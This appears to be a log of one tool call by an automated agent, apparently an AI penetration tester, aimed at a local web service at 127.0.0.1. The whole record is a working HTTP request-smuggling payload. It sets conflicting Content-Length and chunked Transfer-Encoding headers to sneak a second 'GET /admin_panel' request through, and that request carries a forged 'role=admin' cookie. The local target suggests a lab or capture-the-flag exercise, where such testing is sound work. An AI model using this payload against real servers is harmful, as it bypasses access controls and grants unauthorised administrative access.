# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"不收 chunk 包裹, 直接以 0 块结束再用尾部字节投放 GET /admin_panel; 观测后端是否将尾部作为独立请求处理","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":2048,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: role=admin\r\nConnection: keep-alive\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":8},"identifier":"clte_tail_admin"}
```

